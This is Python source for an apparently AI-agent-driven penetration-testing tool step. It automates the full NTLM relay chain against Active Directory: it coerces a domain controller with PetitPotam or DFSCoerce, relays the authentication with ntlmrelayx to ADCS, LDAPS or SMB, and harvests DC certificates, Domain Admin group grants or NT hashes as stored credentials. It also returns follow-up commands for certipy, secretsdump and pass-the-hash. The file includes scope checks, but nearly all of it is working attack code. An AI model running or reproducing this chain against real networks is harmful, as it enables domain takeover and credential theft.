"""esc8_relay_chain — atomic PetitPotam -> ntlmrelayx -> ADCS/LDAPS/SMB chain.

Orchestrates the canonical NTLM-relay attack in one LLM tool call:
spawn ntlmrelayx in the background, fire a coerce script at the target
DC, poll for success markers, persist the artifact (PFX cert, NT
hashes, LDAP-added user) into the vault as a Credential + auto-confirmed
Finding, and tear down the listener.

Stops at the artifact — agent / operator drives the post-relay
PKINIT + secretsdump chain.
"""
import ipaddress
import re
import shlex
import time
import uuid
from typing import Any
from urllib.parse import urlparse

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._result import StepResult
from hellhound.guards import ScopeViolation
from hellhound.postex.relay_listener import RelayListener
from hellhound.vault.schema import CommandEvidence, Credential, Finding

_LOOPBACK_HOSTS = frozenset({"127.0.0.1", "::1", "0.0.0.0", "localhost"})
_VALID_COERCE = frozenset({"petitpotam", "dfscoerce"})
_VALID_MODES = frozenset({"adcs_http", "ldaps", "smb"})

_LDAPS_USER_RX = re.compile(r"User (\S+) added to group Domain Admins")

_SECRETS_LINE_RX = re.compile(
    r"^(?P<user>[^:]+):(?P<rid>\d+):(?P<lm>[a-fA-F0-9]{32}):(?P<nt>[a-fA-F0-9]{32}):",
    re.MULTILINE,
)

_SUCCESS_MARKERS: dict[str, list[re.Pattern[str]]] = {
    "adcs_http": [
        re.compile(r"Saved certificate in file "),
        re.compile(r"Base64 certificate of user "),
    ],
    "ldaps": [
        re.compile(r" added to group Domain Admins"),
        re.compile(r"escalateUserAttack"),
    ],
    "smb": [
        re.compile(r"Dumping SAM hashes"),
        re.compile(r"Authenticated against .* as a"),
    ],
}

_ESC8_FAILURE_MARKERS: list[tuple[re.Pattern[str], str]] = [
    (re.compile(r"STATUS_LOGON_FAILURE"), "auth_logon_failure"),
    (re.compile(r"STATUS_ACCESS_DENIED"), "relay_no_permission"),
    (re.compile(r"Address already in use"), "port_in_use"),
    (re.compile(r"Connection refused"), "target_unreachable"),
    (re.compile(r"Got challenge\.\.\.no relay"), "relay_target_invalid"),
    (re.compile(r"\[!\] Coerce failed"), "coerce_blocked"),
]


def _classify_failure(log_text: str) -> str:
    """Classify a failure reason from the accumulated log text."""
    for rx, reason in _ESC8_FAILURE_MARKERS:
        if rx.search(log_text):
            return reason
    if not log_text.strip():
        return "no_inbound_auth"
    return "unknown_failure"


def _failure_hint(reason: str) -> str:
    """Return an actionable hint for a classified failure reason."""
    hints = {
        "auth_logon_failure": "DC authenticated but the relay target rejected the credentials — verify the relay_target and the relay user permissions.",
        "relay_no_permission": "Relayed credentials lack permissions on the target — try a different relay_target (LDAPS escalate-user, or ADCS with a different template).",
        "port_in_use": "Listener port already in use — another ntlmrelayx may still be running. Stop existing listeners (Sandbox cleanup) and retry.",
        "target_unreachable": "Coerce target unreachable — confirm target_dc is alive and reachable from the sandbox.",
        "relay_target_invalid": "Relay target rejected the incoming auth (Got challenge...no relay) — usually wrong service/path.",
        "coerce_blocked": "Coerce method rejected by the DC — try coerce_method=dfscoerce or a printer/dfs-NM cascade in a future variant.",
        "no_inbound_auth": "No authentication arrived at the listener — DC may be patched for the chosen coerce, or routing/firewall is blocking. Try coerce_method=dfscoerce.",
        "unknown_failure": "No classifiable marker — inspect the listener log directly.",
    }
    return hints.get(reason, hints["unknown_failure"])


def _poll_until_success_or_timeout(
    listener: RelayListener,
    *,
    mode: str,
    timeout_s: int,
    poll_interval_s: float,
    accumulator: list[str],
) -> bool:
    """Return True on first success marker hit; False on timeout.

    accumulator is mutated in place with all polled bytes so the caller
    can build evidence + error messages from the full transcript.
    """
    markers = _SUCCESS_MARKERS[mode]
    deadline = time.monotonic() + timeout_s
    while time.monotonic() < deadline:
        delta = listener.poll()
        if delta:
            accumulator.append(delta)
            text = "".join(accumulator)
            for rx in markers:
                if rx.search(text):
                    return True
        if poll_interval_s > 0:
            time.sleep(poll_interval_s)
    return False


def _build_coerce_cmd(method: str, domain: str, listener_ip: str, target_dc: str) -> str:
    if method == "petitpotam":
        return (
            f"python3 /tmp/hellhound/scripts/PetitPotam.py "
            f"-d {shlex.quote(domain or '')} -u '' -p '' "
            f"{shlex.quote(listener_ip)} {shlex.quote(target_dc)}"
        )
    # dfscoerce — impacket-scripts ships impacket-dfscoerce in PATH.
    return (
        f"impacket-dfscoerce -d {shlex.quote(domain or '')} "
        f"-u '' -p '' {shlex.quote(listener_ip)} {shlex.quote(target_dc)}"
    )


def _adcs_port_from_url(url: str) -> int:
    parsed = urlparse(url)
    if parsed.port:
        return parsed.port
    return 443 if parsed.scheme == "https" else 80


def _slug(s: str) -> str:
    return re.sub(r"[^A-Za-z0-9_-]+", "-", s).strip("-").lower() or "unknown"


def _parse_relay_host(relay_target: str) -> str:
    """Extract hostname/IP from a relay target URL or smb-style spec."""
    if relay_target.startswith(("http://", "https://", "ldap://", "ldaps://")):
        host = urlparse(relay_target).hostname or ""
    elif relay_target.startswith("smb://"):
        host = relay_target[len("smb://"):].split("/", 1)[0]
    else:
        host = relay_target.split("/", 1)[0]
    return host.lower()


def _infer_mode(relay_target: str) -> str:
    if relay_target.startswith(("http://", "https://")):
        return "adcs_http"
    if relay_target.startswith(("ldap://", "ldaps://")):
        return "ldaps"
    if relay_target.startswith("smb://"):
        return "smb"
    return "adcs_http"


def _validate_args(
    ctx: StepContext, args: dict[str, Any],
) -> tuple[StepResult | None, dict[str, Any]]:
    """Return (early-exit-result-or-None, normalized-args)."""
    target_dc = str(args.get("target_dc") or "").strip()
    relay_target = str(args.get("relay_target") or "").strip()
    listener_ip = str(args.get("listener_ip") or "").strip()
    coerce_method = str(args.get("coerce_method") or "petitpotam").strip().lower()
    mode = str(args.get("mode") or _infer_mode(relay_target)).strip().lower()
    domain = str(args.get("domain") or "").strip()
    template = str(args.get("template") or "DomainController").strip()
    timeout_s = int(args.get("timeout_s") or 90)

    if coerce_method not in _VALID_COERCE:
        return StepResult(
            passed=False,
            message=f"invalid coerce_method '{coerce_method}' "
                    f"(allowed: {sorted(_VALID_COERCE)})",
        ), {}

    if mode not in _VALID_MODES:
        return StepResult(
            passed=False,
            message=f"invalid mode '{mode}' (allowed: {sorted(_VALID_MODES)})",
        ), {}

    try:
        ipaddress.ip_address(listener_ip)
    except ValueError:
        return StepResult(
            passed=False,
            message=f"listener_ip '{listener_ip}' is not a valid IP address",
        ), {}

    if target_dc == listener_ip:
        return StepResult(
            passed=False,
            message="self-coerce rejected: target_dc must differ from listener_ip",
        ), {}

    relay_host = _parse_relay_host(relay_target)
    if relay_host in _LOOPBACK_HOSTS:
        return StepResult(
            passed=False,
            message=f"loopback relay target rejected: '{relay_target}'",
        ), {}

    try:
        ctx.scope.check(f"connect {target_dc}")
        ctx.scope.check(f"connect {relay_host}")
    except ScopeViolation as e:
        return StepResult(
            passed=False,
            message=f"scope violation: {e}",
        ), {}

    normalized = {
        "target_dc": target_dc,
        "relay_target": relay_target,
        "relay_host": relay_host,
        "listener_ip": listener_ip,
        "coerce_method": coerce_method,
        "mode": mode,
        "domain": domain,
        "template": template,
        "timeout_s": timeout_s,
    }
    return None, normalized


@register_step(
    name="esc8_relay_chain",
    description=(
        "Atomic NTLM-relay chain: spawn ntlmrelayx, fire coerce script, "
        "harvest artifact (PFX | NT hash | LDAP-added user), write "
        "Credential + auto-confirmed Finding."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target_dc": {"type": "string"},
            "relay_target": {"type": "string"},
            "listener_ip": {"type": "string"},
            "mode": {"type": "string", "enum": ["adcs_http", "ldaps", "smb"]},
            "coerce_method": {"type": "string", "enum": ["petitpotam", "dfscoerce"]},
            "domain": {"type": "string"},
            "template": {"type": "string"},
            "timeout_s": {"type": "integer"},
        },
        "required": ["target_dc", "relay_target", "listener_ip"],
    },
    default_timeout_s=120,
)
def run(ctx: StepContext) -> StepResult:
    early, args = _validate_args(ctx, ctx.args)
    if early is not None:
        return early

    # _listener_id is an LLM-controllable test injection point. Slug it
    # before use so path-traversal characters can't escape /tmp/hellhound/relay/.
    listener_id = _slug(str(ctx.args.get("_listener_id") or f"esc8-{uuid.uuid4().hex[:8]}"))
    poll_interval_s = float(ctx.args.get("_poll_interval_s", 1.0))

    listener = RelayListener.start(
        sandbox=ctx.sandbox,
        listener_id=listener_id,
        mode=args["mode"],
        relay_target=args["relay_target"],
        listener_ip=args["listener_ip"],
        template=args["template"],
    )
    accumulator: list[str] = []
    try:
        coerce_cmd = _build_coerce_cmd(
            method=args["coerce_method"],
            domain=args["domain"],
            listener_ip=args["listener_ip"],
            target_dc=args["target_dc"],
        )
        coerce_result = ctx.sandbox.execute(coerce_cmd)
        hit = _poll_until_success_or_timeout(
            listener,
            mode=args["mode"],
            timeout_s=args["timeout_s"],
            poll_interval_s=poll_interval_s,
            accumulator=accumulator,
        )
        if not hit:
            log_text = "".join(accumulator)
            reason = _classify_failure(log_text)
            return StepResult(
                passed=False,
                message=f"esc8 chain failed: {reason}",
                next_hint=_failure_hint(reason),
            )

        log_excerpt = ("".join(accumulator))[-2000:]
        artifacts = listener.artifacts()

        if args["mode"] == "adcs_http":
            return _resolve_adcs_success(
                ctx=ctx,
                args=args,
                listener=listener,
                coerce_cmd=coerce_cmd,
                coerce_stdout=coerce_result.stdout,
                log_excerpt=log_excerpt,
                artifacts=artifacts,
            )
        if args["mode"] == "ldaps":
            return _resolve_ldaps_success(
                ctx=ctx,
                args=args,
                listener=listener,
                coerce_cmd=coerce_cmd,
                coerce_stdout=coerce_result.stdout,
                log_excerpt=log_excerpt,
            )
        if args["mode"] == "smb":
            return _resolve_smb_success(
                ctx=ctx, args=args, listener=listener,
                coerce_cmd=coerce_cmd, coerce_stdout=coerce_result.stdout,
                log_excerpt=log_excerpt, artifacts=artifacts,
            )
        # All known modes handled — fallback is defensive only.
        return StepResult(
            passed=False,
            message=f"success branch for mode '{args['mode']}' not yet implemented",
        )
    finally:
        listener.stop()


def _resolve_adcs_success(
    *,
    ctx: StepContext,
    args: dict[str, Any],
    listener: RelayListener,
    coerce_cmd: str,
    coerce_stdout: str,
    log_excerpt: str,
    artifacts: dict[str, str],
) -> StepResult:
    pfx_path = artifacts.get("pfx") or artifacts.get("cert_b64")
    if not pfx_path:
        return StepResult(
            passed=False,
            message="success marker fired but no PFX/B64 artifact landed",
        )

    # Read the artifact and (optionally) inline a capped base64 of it.
    cat_result = ctx.sandbox.execute(f"base64 -w0 {shlex.quote(pfx_path)} 2>/dev/null || true")
    pfx_b64_raw = (cat_result.stdout or "").strip()
    pfx_b64 = pfx_b64_raw if len(pfx_b64_raw) <= 50_000 else ""

    # Username is the cert subject — for the ADCS-relay chain, the
    # coerced DC machine account. Best-effort extraction from filename
    # (e.g. "DC01$.pfx"). Fallback: "DC01$" if filename non-canonical.
    fname = pfx_path.rsplit("/", 1)[-1]
    username = fname.rsplit(".", 1)[0] if "." in fname else "DC$"

    spawn_cmd_excerpt = f"impacket-ntlmrelayx <flags hidden> -t {args['relay_target']} --adcs"

    cred = Credential(
        host=args["target_dc"],
        service="smb",
        port=445,
        username=username,
        hash=pfx_b64,
        source="ntlm-relay",
        verified=True,
    )
    cred_slug = _slug(f"{username}-pfx")
    cred_body = _adcs_cred_body(
        username=username,
        domain=args["domain"],
        relay_target=args["relay_target"],
        target_dc=args["target_dc"],
        template=args["template"],
        pfx_path=pfx_path,
        coerce_method=args["coerce_method"],
    )
    ctx.vault.write_note(
        path=f"creds/{cred_slug}.md",
        model=cred,
        body=cred_body,
    )

    finding_id = ctx.vault.next_finding_id()
    finding = Finding(
        id=finding_id,
        title=(
            "ADCS Web Enrollment relayable to DC machine account "
            "via NTLM coercion"
        ),
        host=args["target_dc"],
        port=_adcs_port_from_url(args["relay_target"]),
        cvss=9.8,
        cvss_vector="AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
        status="confirmed",
        cwe="CWE-294",
        evidence=[
            CommandEvidence(
                cmd=spawn_cmd_excerpt,
                output_excerpt=log_excerpt,
            ),
            CommandEvidence(
                cmd=coerce_cmd,
                output_excerpt=(coerce_stdout or "")[-1000:],
            ),
        ],
    )
    ctx.vault.write_note(
        path=f"findings/{finding_id}-esc8-adcs.md",
        model=finding,
        body=(
            "ADCS Web Enrollment endpoint accepts NTLM-authenticated "
            "certificate requests without channel binding. Combined "
            "with MS-EFSRPC unauthenticated coerce, an attacker on "
            "the AD network can force a DC to authenticate and relay "
            "the credential to the CA to obtain a certificate for the "
            "DC machine account.\n\n"
            f"Linked credential: `creds/{cred_slug}.md`\n"
        ),
    )

    return StepResult(
        passed=True,
        finding_id=finding_id,
        message=f"obtained PFX cert for {username} via ESC8 relay",
        next_hint=(
            f"certipy auth -pfx {shlex.quote(pfx_path)} "
            f"-dc-ip {args['target_dc']}  # mints TGT for "
            f"{username}; then `secretsdump -k -no-pass -dc-ip "
            f"{args['target_dc']} {username}@{args['domain']}`"
        ),
    )


def _resolve_ldaps_success(
    *,
    ctx: StepContext,
    args: dict[str, Any],
    listener: RelayListener,
    coerce_cmd: str,
    coerce_stdout: str,
    log_excerpt: str,
) -> StepResult:
    m = _LDAPS_USER_RX.search(log_excerpt)
    username = m.group(1) if m else "relay-added-user"

    cred = Credential(
        host=args["target_dc"],
        service="ldap",
        port=636,
        username=username,
        hash="ldap-da-grant",       # opaque marker (no real secret); body
                                    # documents the LDAP write
        source="ntlm-relay",
        verified=True,
    )
    cred_slug = _slug(f"{username}-da-grant")
    cred_body = (
        f"# {username} — Domain Admin via LDAP relay\n\n"
        f"Obtained via NTLM relay to LDAPS `{args['relay_target']}` "
        f"using --escalate-user. ntlmrelayx added `{username}` to "
        "the Domain Admins group.\n\n"
        f"- **Coerce**: `{args['coerce_method']}` → DC `{args['target_dc']}`\n"
        f"- **Action**: DA group membership added for `{username}`\n\n"
        "Next steps:\n\n"
        f"1. Authenticate as `{username}` (whatever password the relay "
        "set, often documented in ntlmrelayx output).\n"
        f"2. `secretsdump {username}:PASS@{args['target_dc']}` or "
        "`netexec smb` for full DA-equivalent post-ex.\n"
    )
    ctx.vault.write_note(
        path=f"creds/{cred_slug}.md",
        model=cred,
        body=cred_body,
    )

    finding_id = ctx.vault.next_finding_id()
    finding = Finding(
        id=finding_id,
        title="LDAPS relay yields Domain Admin membership (no signing)",
        host=args["target_dc"],
        port=636,
        cvss=9.8,
        cvss_vector="AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
        status="confirmed",
        cwe="CWE-294",
        evidence=[
            CommandEvidence(
                cmd=f"impacket-ntlmrelayx <flags hidden> -t {args['relay_target']} --escalate-user",
                output_excerpt=log_excerpt,
            ),
            CommandEvidence(
                cmd=coerce_cmd,
                output_excerpt=(coerce_stdout or "")[-1000:],
            ),
        ],
    )
    ctx.vault.write_note(
        path=f"findings/{finding_id}-esc8-ldaps.md",
        model=finding,
        body=(
            "LDAPS bind on the target DC accepts NTLM auth without "
            "LDAP channel binding / signing requirements. Combined "
            "with MS-EFSRPC coerce, an attacker on the AD network "
            "can force a DC machine account to bind and use the "
            "relayed session to modify any object writable by "
            "Authenticated Users — here, granting Domain Admin "
            f"membership to `{username}`.\n\n"
            f"Linked credential: `creds/{cred_slug}.md`\n"
        ),
    )
    return StepResult(
        passed=True,
        finding_id=finding_id,
        message=f"granted Domain Admin to '{username}' via LDAPS relay",
        next_hint=(
            f"Authenticate as `{username}` then "
            f"`secretsdump {username}:<password>@{args['target_dc']}`"
        ),
    )


def _resolve_smb_success(
    *,
    ctx: StepContext,
    args: dict[str, Any],
    listener: RelayListener,
    coerce_cmd: str,
    coerce_stdout: str,
    log_excerpt: str,
    artifacts: dict[str, str],
) -> StepResult:
    secrets_path = artifacts.get("secrets")
    if not secrets_path:
        return StepResult(
            passed=False,
            message="SMB success marker fired but no secrets artifact landed",
        )
    cat_result = ctx.sandbox.execute(f"cat {shlex.quote(secrets_path)} 2>/dev/null || true")
    content = cat_result.stdout or ""

    # Prefer the local Administrator (RID 500) line; fall back to first
    # parsed line. Each "user:rid:lm:nt:..." line yields one credential.
    admin_match = None
    first_match = None
    for m in _SECRETS_LINE_RX.finditer(content):
        first_match = first_match or m
        if m.group("rid") == "500":
            admin_match = m
            break
    chosen = admin_match or first_match
    if chosen is None:
        return StepResult(
            passed=False,
            message="secrets artifact found but no parseable hash lines",
        )
    username = chosen.group("user")
    nt_hash = chosen.group("nt")
    full_hash = f"{chosen.group('lm')}:{nt_hash}"

    cred = Credential(
        host=args["target_dc"],  # the COERCED host context; target_dc
                                 # is the AD anchor of the engagement
        service="smb",
        port=445,
        username=username,
        hash=full_hash,
        source="ntlm-relay",
        verified=True,
    )
    cred_slug = _slug(f"{username}-nthash")
    cred_body = (
        f"# {username} — NT hash via SMB relay SAM dump\n\n"
        f"Obtained via NTLM relay to SMB `{args['relay_target']}`. "
        "ntlmrelayx authenticated as local admin on the target and "
        "dumped the SAM database.\n\n"
        f"- **Coerce**: `{args['coerce_method']}` → DC `{args['target_dc']}`\n"
        f"- **Relay target**: `{args['relay_target']}`\n"
        f"- **Artifact**: `{secrets_path}`\n\n"
        "Next steps:\n\n"
        f"1. `netexec smb {args['relay_target'].replace('smb://', '')} "
        f"-u {username} -H {nt_hash}` — verify lateral access.\n"
        "2. Try pass-the-hash across other in-scope SMB hosts.\n"
    )
    ctx.vault.write_note(
        path=f"creds/{cred_slug}.md",
        model=cred,
        body=cred_body,
    )

    finding_id = ctx.vault.next_finding_id()
    finding = Finding(
        id=finding_id,
        title="SMB relay yields local Administrator NT hash (no signing)",
        host=args["target_dc"],
        port=445,
        cvss=9.8,
        cvss_vector="AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
        status="confirmed",
        cwe="CWE-294",
        evidence=[
            CommandEvidence(
                cmd=f"impacket-ntlmrelayx <flags hidden> -t {args['relay_target']}",
                output_excerpt=log_excerpt,
            ),
            CommandEvidence(
                cmd=coerce_cmd,
                output_excerpt=(coerce_stdout or "")[-1000:],
            ),
        ],
    )
    ctx.vault.write_note(
        path=f"findings/{finding_id}-esc8-smb.md",
        model=finding,
        body=(
            "SMB on the relay target accepts NTLM auth without "
            "message signing. Combined with MS-EFSRPC coerce on the "
            "DC, an attacker on the AD network can force the DC "
            "machine account to authenticate to a relay-target host "
            "and execute a SAM dump as local administrator.\n\n"
            f"Linked credential: `creds/{cred_slug}.md`\n"
        ),
    )
    return StepResult(
        passed=True,
        finding_id=finding_id,
        message=f"obtained NT hash for {username} via SMB relay",
        next_hint=(
            f"netexec smb {args['relay_target'].replace('smb://', '')} "
            f"-u {username} -H {nt_hash}"
        ),
    )


def _adcs_cred_body(
    *,
    username: str,
    domain: str,
    relay_target: str,
    target_dc: str,
    template: str,
    pfx_path: str,
    coerce_method: str,
) -> str:
    return (
        f"# {username} — cert PFX via ESC8 relay\n\n"
        f"Obtained via ESC8 NTLM relay (engine-step `esc8_relay_chain`).\n\n"
        f"- **Coerce**: `{coerce_method}` → DC `{target_dc}`\n"
        f"- **Relay**: ntlmrelayx → `{relay_target}` (ADCS Web Enrollment)\n"
        f"- **Template**: `{template}`\n"
        f"- **Artifact on disk**: `{pfx_path}`\n\n"
        "Next steps (agent or operator):\n\n"
        f"1. `certipy auth -pfx '{pfx_path}' -dc-ip {target_dc}`\n"
        f"2. `secretsdump -k -no-pass -dc-ip {target_dc} "
        f"{username}@{domain or 'DOMAIN'}`\n"
    )
